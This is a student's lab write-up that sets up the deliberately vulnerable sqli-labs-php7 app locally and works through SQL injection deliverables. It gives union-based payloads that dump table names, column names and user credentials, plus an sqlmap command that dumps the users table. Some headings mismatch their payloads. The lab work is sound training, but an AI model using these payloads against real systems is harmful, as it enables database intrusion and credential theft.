## Preparation
**I DONT KNOW HOW I DID IT BUT I MADE IT HAPPEN**

* Mysqld configuration on Kali:
```
sudo systemctl enable mysqld 
sudo systemctl start mysqld
sudo mysql_secure_installation
```

Note, current root password for mysql is nothing so hit [Enter]
```
Switch to unix_socket authentication [Y/n] n
Change the root password? [Y/n] Y
Remove anonymous users? 
Disallow root login remotely? [Y/n] y[Y/n] y
Remove test database and access to it? [Y/n] y
Reload privilege tables now? [Y/n] y
Switch to unix_socket authentication [Y/n] n
Change the root password? [Y/n] Y
Remove anonymous users? 
Disallow root login remotely? [Y/n] y[Y/n] y
Remove test database and access to it? [Y/n] y
Reload privilege tables now? [Y/n] y
```

clone the sqli-labs-php git repository
```
mkdir -p ~/sec335/week9
cd ~/sec335/week9
git clone https://github.com/skyblueee/sqli-labs-php7.git
cd sqli-labs-php7
```

edit sql-connections/db-creds.inc
```
sudo nano sql-connections/db-creds.inc
```

## Start application
access the application and click on the Setup/reset Database for labs link.
```
pwd
php -S 127.0.0.1:8090 -t .
```
* navigate to `127.0.0.1:8090` in browser search bar
* `127.0.0.1:8090/sql-connections/setup-db.php`

## Deliverables
Add increased error handling and a debug statement for the raw sql as shown below. By default php8 will suppress many of the error messages.
```
cd /sec335/sqli-labs-php7/Less-1
sudo nano index.php
```
![image](https://user-images.githubusercontent.com/90120192/201202307-8861016f-a13a-43a4-877f-88413a9207b3.png)

Do the walkthrough, get screenshots for
```
cd /sec335/sqli-labs-php7
php -S 127.0.0.1:8090 -t .
```
* in web browser: `localhost/sqli-labs-php7/Less-1/`

### Deliverable 1. Display the Login name and password for arbitrary user
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=1
```
### Deliverable 2. Error condition when number of columns are exceeded
```
127.0.0.1:8090/sqli-labs-php7/Less-1/?id=1' order by 4%20--+
```
### Deliverable 3. A Union select that displays your own value for login name and password
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,user(),database()%20--+
```
### Deliverable 4. Another union that displays the mysql user and database
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--+
```
Deliverable 5. A union that dumps all the tables in the current database
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database()--+
```
Deliverable 6. A union that dumps all the usernames and passwords
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,group_concat(username),group_concat(password) from users --+
```
### Deliverable 7.  Figure out how to run sqlmap against the vulnerable uri:  http://127.0.0.1:8090/Less-1?id=1
* Run this using Medium Difficulty and Intermediate Enumeration.
* Figure out how to dump the contents of the users table in the security database.
* Provide a screenshot showing the results of dumping the user's table.
```
sqlmap -u http://127.0.0.1:8090/Less-1/?id=1 -T users --level 2 --risk 2 --dump
```
I just said yes to all the prompts

![image](https://user-images.githubusercontent.com/90120192/201976885-e942777d-c40e-4ab6-ba55-2baeed0b56a9.png)

![image](https://user-images.githubusercontent.com/90120192/201976954-a75b4635-ba38-46aa-8ef0-6ae710d09648.png)
